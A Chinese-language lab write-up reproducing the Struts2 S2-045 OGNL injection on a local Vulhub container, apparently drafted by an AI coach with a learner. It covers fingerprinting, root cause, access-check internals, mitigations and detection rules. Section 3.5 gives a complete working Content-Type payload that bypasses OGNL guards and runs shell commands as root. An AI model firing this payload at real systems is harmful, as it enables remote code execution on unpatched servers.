# Struts2 S2-045 远程代码执行（CVE-2017-5638）

> D18（2026-12-28）复现笔记，陪练起草，用户已读、无修改意见。状态：RCE 已打通（root，payload 用户亲手发）；Content-Type 里的 OGNL 注入验证；Struts 2.3.30 的访问检查机制白盒核实。
> 原始证据在 [raw/](raw/)，索引见 [raw/evidence.md](raw/evidence.md)；陪练从宿主机发的探测和引用的源码见 [raw/coach-probes.md](raw/coach-probes.md)；原理问答见 [notes/2026-12-28-struts2-s2-045-问答.md](../../notes/2026-12-28-struts2-s2-045-问答.md)。

## 1. 环境

| 项 | 值 | 证据 |
|---|---|---|
| 靶场 | Vulhub `struts2/s2-045`，镜像 `vulhub/struts2:2.3.30`，容器 `s2-045-struts2-1`，宿主端口 **8091** | — |
| 端口覆盖 | 新增 `D:\Dev\vulhub\struts2\s2-045\docker-compose.override.yml`（`ports: !override "8091:8080"`）。宿主 8080 被 dvwa 虚拟机的 NAT 占着，写法同 Shiro | — |
| Web 容器 | Jetty 9.2.11.v20150529（响应头 `Server:`）、Debian 9（stretch）、OpenJDK 8 | [raw/01-baseline.txt](raw/01-baseline.txt)、[raw/container-landing.txt](raw/container-landing.txt) |
| 启动方式 | 1 号进程 `java … jetty:run`（Maven 插件），项目目录 `/usr/src`，以 **root** 运行 | [raw/container-jars.txt](raw/container-jars.txt) |
| 组件版本 | struts2-core 2.3.30、xwork-core 2.3.30、ognl 3.0.19、commons-fileupload 1.3.2、commons-io 2.2 | [raw/container-jars.txt](raw/container-jars.txt) |
| 应用 | 文件上传示例，action 类 `org.pwntester.action.FileUploadAction`。webapp 只有三样：`WEB-INF/web.xml`、`pages/upload.jsp`、`pages/upload-success.jsp` | [raw/app-struts-xml.txt](raw/app-struts-xml.txt)、[raw/app-FileUploadAction-java.txt](raw/app-FileUploadAction-java.txt) |
| 关键配置 | `struts.devMode=false`、`struts.ognl.allowStaticMethodAccess=false`、`struts.action.extension=action,,`、`struts.multipart.parser=jakarta`，四项都是框架默认值，应用没有改 | [raw/struts-default-properties-and-webapp.txt](raw/struts-default-properties-and-webapp.txt) |
| 攻击机 | Kali `192.168.56.103`，访问 `http://192.168.56.1:8091/` | — |

```bash
cd D:\Dev\vulhub\struts2\s2-045 && docker compose up -d
```

## 2. 指纹

按可靠程度排，前三条今天实测：

1. **后缀决定进不进框架**（唯一变量对照，用户亲手发）：

   | 请求 | 响应 | 证据 |
   |---|---|---|
   | `GET /notexist.action` | 200，页面和首页一样（上传表单） | [raw/07-fingerprint-404.txt](raw/07-fingerprint-404.txt) |
   | `GET /notexist.txt` | 404，`Powered by Jetty://`（容器页） | [raw/08-fingerprint-other-ext.txt](raw/08-fingerprint-other-ext.txt) |
   | `GET /doUpload.action` | 200，同上表单页 | [raw/09-get-doUpload-action.txt](raw/09-get-doUpload-action.txt) |

   原理：`web.xml` 把 Struts 过滤器挂在 `/*`，框架靠后缀判断请求归不归自己管，规则是 `struts.action.extension=action,,`（`.action` 或无后缀）。`.txt` 不在名单里，框架当静态文件去找，找不到交回容器报 404。所以「带 `.action` 的假路径返回 200、换别的后缀返回 404」是这个应用上最硬的一条指纹。
2. **表单地址**：`action="/doUpload.action;jsessionid=…"`，`.action` 后缀加会话编号拼进 URL（Java 的 URL 重写）。
3. **页面标题** `Struts2 Showcase - Fileupload sample`：这个应用自报，别的应用不一定写。
4. **`<table class="wwFormTable">`、输入框 id `doUpload_upload`**：Struts2 表单标签生成的风格。**这条是陪练的经验，今天没验证。**
5. **不能单独当指纹的**：`JSESSIONID` 只说明是 Java Web 应用；`Server: Jetty(...)` 只说明容器。Struts2 是跑在容器里的框架，Tomcat、WebLogic 都可能。
6. **执行表写的「`struts` 报错页」在这个靶场看不到**：应用 `struts.xml` 写了 `<default-action-ref name="doUpload" />`，找不到的 action 名都交给它；`devMode` 关着。换一个没配默认 action 的应用，同一个请求才会得到框架的 "There is no Action mapped for…" 报错页。

白盒：`struts-default.xml` 里的排除名单见 [raw/struts-default-excluded-classes.txt](raw/struts-default-excluded-classes.txt)。

## 3. 利用

### 3.1 官方 PoC：证明 Content-Type 里的 `%{…}` 被求值

Vulhub README 原文：`POST /`，`Content-Type: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('vulhub',233*233)}.multipart/form-data`。用户亲手发（[raw/03-poc-ognl.txt](raw/03-poc-ognl.txt)）：

- 响应头多出 `vulhub: 54289`（233×233，服务器算的）
- 状态码 200，响应体从表单页变成「上传结果」页（495 字节，四个字段为空）
- 全程不报错
- `vulhub: 54289` 不是回显：`vulhub` 是表达式里指定的头名，`54289` 是服务器算出来的值，请求原文里没有这个数。判据是「响应里出现了请求里没有的值」
- 这一步只证明「表达式被求值」。`addHeader` 是响应对象上的无害方法，没有执行命令、没有落地，不算 RCE；RCE 的证据是 3.5 的回显和落地

### 3.2 根因链

| 步骤 | 发生了什么 | 证据 |
|---|---|---|
| 1 | Content-Type 里含 `multipart/form-data` 字样，Struts 判定是上传请求，交给上传解析器（commons-fileupload 1.3.2） | `struts.multipart.parser=jakarta`，raw/struts-default-properties-and-webapp.txt 第 69 行 |
| 2 | 解析器发现 Content-Type 不是以 `multipart/` 开头，抛 `InvalidContentTypeException` | 容器日志每次都有 |
| 3 | **异常消息原样带着整个 Content-Type**。日志那行的末尾就是 payload 原文，用户输入就这样进了错误消息 | [raw/container-logs.txt](raw/container-logs.txt) 第 189、609 行 |
| 4 | Struts 把这条错误消息当「待显示的文案」处理，这一步对文字里的 `%{…}` 做 OGNL 求值 | 官方 PoC 的 `vulhub: 54289` |
| 5 | 表达式被当成代码执行 | 本节其余部分 |

第 4 步是漏洞本身。**这是 Apache S2-045 公告的说法；具体落在哪个类哪一行，今天没做源码级核对，标待验证。**

### 3.3 为什么不能直接执行命令：访问检查（白盒）

从容器里解出 `struts-default.xml`，再对照 Apache 官方仓库 tag `STRUTS_2_3_30` 的 `SecurityMemberAccess.java`（摘录见 [raw/coach-probes.md](raw/coach-probes.md) 附录）：

- **排除名单**：14 个类，`java.lang.Object / Runtime / System / Class / ClassLoader / Shutdown / ProcessBuilder`、`ognl.OgnlContext / ClassResolver / TypeConverter / MemberAccess / DefaultMemberAccess`、`com.opensymphony.xwork2.ognl.SecurityMemberAccess`、`com.opensymphony.xwork2.ActionContext`；3 个包前缀，`java.lang.`、`ognl`、`javax`。运行时读到的数量是 14 和 3，和配置一致。
- **门卫 `SecurityMemberAccess.isAccessible` 的检查顺序**：
  1. 包检查：目标的包、或成员声明类的包，以名单里的前缀开头，拒。
  2. 类检查：目标是 `Object` 或 `Class`，拒；再查名单。
  3. 静态成员：`allowStaticMethodAccess` 为 false 时一律拒。框架默认就是 false，`default.properties` 第 208 行。
- **读静态字段不经过门卫。**实测 `@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` 读到了，尽管 `ognl.OgnlContext` 在名单上；`@org.apache.commons.io.IOUtils@DIR_SEPARATOR` 也读到了。判读依据：回显里的 `@79167e30` 是 JVM 给对象的身份哈希，不在请求原文里，只有真的读到对象才会出现。机制上是读静态字段走直接反射、不调门卫，调静态方法和构造器会调；这一层是从行为反推的，没读 OGNL 源码核对。
- **日志文案 `Target class [X] is excluded!` 有误导性。**今天五条这种警告（`java.lang.Runtime`、`ProcessBuilder`、`java.beans.Statement` 两条、`java.lang.Integer`）的真实原因都是「访问目标是 `Class` 对象」这条硬规则，和名单无关。`java.beans.Statement` 根本不在名单上，照样被拦。

### 3.4 五次尝试对照

| # | 做法 | 谁发的 | 结果 | 日志 | 结论 |
|---|---|---|---|---|---|
| 1 | 直接调 `@java.lang.Runtime@getRuntime().exec(…)` | 用户，第 4 步，[raw/04-runtime-direct.txt](raw/04-runtime-direct.txt) | 无回显，200 | 123 行 `Runtime is excluded` | 静态方法被拒 |
| 2 | `new java.beans.Statement(…)` 代为调用 | 陪练宿主侧探测 | 无回显 | 381、414 行 `Statement is excluded` | `new` 被拒，和名单无关 |
| 3 | 只清 `OgnlUtil` 的两份名单，不换门卫 | 用户，第 5 步，[raw/05-rce-echo.txt](raw/05-rce-echo.txt) | 无回显，200 | 220 行 `ProcessBuilder is excluded` | 清名单**不会**放行 `new` |
| 4 | 流传写法 `(#_memberAccess?(#_memberAccess=#dm):(…))` | 没跑 | — | — | `#_memberAccess` 在 2.3.30 里读不到，「如果」分支不成立；能起作用的本来就是「否则」分支 |
| 5 | 清名单，再 `#context.setMemberAccess(#dm)` | 用户，第 6 步，[raw/06-rce.txt](raw/06-rce.txt) | **`uid=0(root)`** | 609 行解析异常，之后没有任何 `is excluded`；640 行起 `Response is committed` | 打通 |

**清名单的真正作用**：不是放行 `new`，是让 `#context.setMemberAccess(#dm)` 这一步通过包检查。`setMemberAccess` 声明在 `ognl` 包里，名单没清之前这次调用本身会被拦；清空后它才过得去。过去之后门卫换成 OGNL 自带的默认门卫，默认门卫不查 `Class`、不拒 `new`，后面的 `new` 才放行。**证据是第 3 行和第 5 行只差这一环。**

两个作用域不同：清掉的两份名单挂在单例 `OgnlUtil` 上，是全局的，之后复读仍是 0 和 0，到容器重启为止；换门卫是推断为请求级（`ValueStack` 每请求新建），没有单独验证。

> **陪练的更正记录**：① 曾对用户说「黑名单拦住了 Runtime」，不准确，真实原因是「静态成员一律拒、`Class` 目标一律拒」两条硬规则；② 曾让用户「别跑流传版」，错误，读静态字段不经门卫；③ 第 5 步的修正版删掉了 `setMemberAccess` 一环，导致失败。根因都是没先读门卫源码就下判断。另外，说这些话的时候，黑盒证据只能支撑「被拦」这个结果，支撑不了「因为名单」这个原因；结果被当成原因说了出去。

### 3.5 打通的 payload（用户执行）

```bash
curl -sS -i --max-time 15 -X POST -H "Content-Type: %{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#u=#context['com.opensymphony.xwork2.ActionContext.container'].getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#u.getExcludedPackageNames().clear()).(#u.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)).(#cmd='id | tee /tmp/d18-success').(#cmds={'/bin/sh','-c',#cmd}).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}.multipart/form-data" http://192.168.56.1:8091/ | tee ~/pt/D18/06-rce.txt
```

分五段：

1. `#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS`：读静态字段，取 OGNL 自带的默认门卫。
2. `#context['…ActionContext.container'].getInstance(…)`：从 Struts 容器取 `OgnlUtil`。
3. 两次 `clear()`：清空包名单和类名单。
4. `#context.setMemberAccess(#dm)`：换门卫。
5. `/bin/sh -c 'id | tee /tmp/d18-success'`：`ProcessBuilder` 启动进程，输出经 `IOUtils.copy` 写进响应输出流，`flush()` 推出去。

流的方向容易看反。Java 流的名字说的是对当前 JVM 而言是输入还是输出：`Process.getInputStream()` 是「流进我」，内容是子进程的标准输出，读它就是读命令打印的内容；`response.getOutputStream()` 是「流出我」，流向客户端。`copy(源, 目的地)` 从命令的输出读、往响应体写。

结果（[raw/06-rce.txt](raw/06-rce.txt)、[raw/container-landing.txt](raw/container-landing.txt)）：

- 响应体 `uid=0(root) gid=0(root) groups=0(root)`，`Date: … 10:19:30 GMT`
- 容器内 `/tmp/d18-success`：39 字节，同样内容，属主 root，修改时间 `10:19:30.343767065 UTC`，和响应同一秒

**副作用**（同时是检测线索）：响应头只剩 `Date`、`Server`、`Transfer-Encoding: chunked`，`Content-Type`、`Set-Cookie`、`Content-Length` 都没了；curl 报 `(18) transfer closed with outstanding read data remaining`。原因由日志坐实：`flush()` 把响应提前提交，之后 Struts 渲染结果页时抛 `IllegalStateException: Response is committed`，想返回 500 也发不出去，连接关闭，分块响应没收尾。客户端看到的是「200 加半截响应」，服务端日志里是 ERROR。两个细节：`flush()` 之所以能把响应发出去，是因为 HTTP 必须先发头再发体，强制发体等于强制提交响应头；它之所以发生在命令执行完之后，是因为 `IOUtils.copy` 读到子进程的流结束才返回，流结束意味着进程已退出。

## 4. 修复

| 方案 | 内容 | 这个靶场能不能验 |
|---|---|---|
| 升级，根治 | 2.3.32 或 2.5.10.1 及以上，以 Apache 的 S2-045 公告为准 | 不能，镜像钉死 2.3.30 |
| 缓解一 | 自己实现上传解析器，拒绝不以 `multipart/form-data; boundary=` 开头的 Content-Type。官方公告给的临时办法 | 不能，要改应用 |
| 缓解二 | 在 WAF 或反向代理上拦 Content-Type 含 `%{` 的请求 | 不能，环境里没有 WAF |

修复切断的是 3.2 那条链里的一环。修复版本具体改的是哪一环，陪练没查过对应代码，**待查**。

验证方法留给以后：修复后重放 3.5 的 payload，响应里不该有 `uid=`，容器 `/tmp` 不该有落地文件。

## 5. 检测

以下行号对应 [raw/container-logs.txt](raw/container-logs.txt)：

| 日志原文（节选） | 行号 | 说明什么 |
|---|---|---|
| `Unable to parse request` 加 `InvalidContentTypeException: … content type header is %{…` | 189、609 等 | **有人在试。**每个带 `%{` 的 Content-Type 都会留下，成功失败都一样。它出现在解析阶段，早于任何求值，是最可靠的告警依据 |
| `Target class [class java.lang.Runtime] is excluded!` | 123、220 等 | **试了，被拦下了** |
| `IllegalStateException: Response is committed`，后面跟 `Could not send response error 500` | 640–967 | **回显式 payload 打成了。**局限：只有往响应流里写并 `flush()` 的 payload 才会留下，官方的 `addHeader` 版本不会 |

网络侧规则，示意，没在环境里跑过：

```
alert http any any -> $HOME_NET any (msg:"Struts2 S2-045 OGNL in Content-Type"; \
  flow:to_server,established; content:"%{"; http_header; content:"#context"; http_header; \
  classtype:attempted-admin; sid:1000001; rev:1;)
```

依据：正常的 `multipart/form-data` 请求头里不会出现 `%{` 和 `#context`。

主机侧：`java` 进程下出现 `sh` 等异常子进程；`/tmp` 陌生文件。

## 复现时间线（UTC，北京时间加 8 小时）

| 时间 | 事件 |
|---|---|
| 06:18 | 基线 `GET /`：200，上传表单，1078 字节 |
| 06:30 | `HEAD /` 对照：只有头没有体 |
| 07:19 | 官方 PoC：`vulhub: 54289`，响应体变成结果页 |
| 07:19–08:48 | 环境全停（Docker Desktop、Kali 都停了）。原因是用户当时在另一个对话里让它「关一下环境」，收工前确认。同一个环境不能同时在两个对话里操作 |
| 08:52 | 第 4 步直接调 `Runtime`：无回显，日志 123 行 |
| 08:54 | 陪练经通道补取基线，覆盖了 0 字节的 `01-baseline.txt` |
| 09:00–10:15 | 陪练从宿主机发只读探测，见 [raw/coach-probes.md](raw/coach-probes.md) |
| 09:54 | 第 5 步只清名单：无回显，日志 220 行 |
| 约 10:15 | 陪练探测 X：清名单加 `setMemberAccess`，静态调用回显 `7` |
| 10:19:30 | **用户发第 6 步：`uid=0(root)` 回显，`/tmp/d18-success` 落地** |
| 10:25 | 容器取证 |
| 10:36 | `GET /notexist.action`：200，表单页 |
| 10:57 | `GET /notexist.txt`：404，Jetty 页 |
| 11:08 | `GET /doUpload.action`：200，表单页 |

## 待验证和没做的分支

- **同一个 `doUpload`，GET 渲染表单页，POST 伪造 Content-Type 渲染结果页，差在哪一步没查清。**`upload()` 无条件返回 `SUCCESS`，按配置应是结果页；webapp 里没有校验文件。下一步的查法：打开 Struts 调试日志看 GET 那次在哪一环返回。
- 3.2 第 4 步的具体代码位置。
- 修复版本具体改了哪一环。
- 升级后的修复验证。
- 不回显、只落地的 RCE 版本（比如 `touch` 加 `addHeader` 标记），以及它和回显版在日志上的差别。
- `#_memberAccess` 读不到的内部存储机制，只确认了现象。
- 「`IOUtils.copy` 读到流结束才返回，所以命令不结束响应就不回」是库语义的推论，没在靶场上用 `sleep` 验证。
- 「读静态字段走直接反射、不调门卫」是从行为反推的，没读 OGNL 3.0.19 的源码核对。
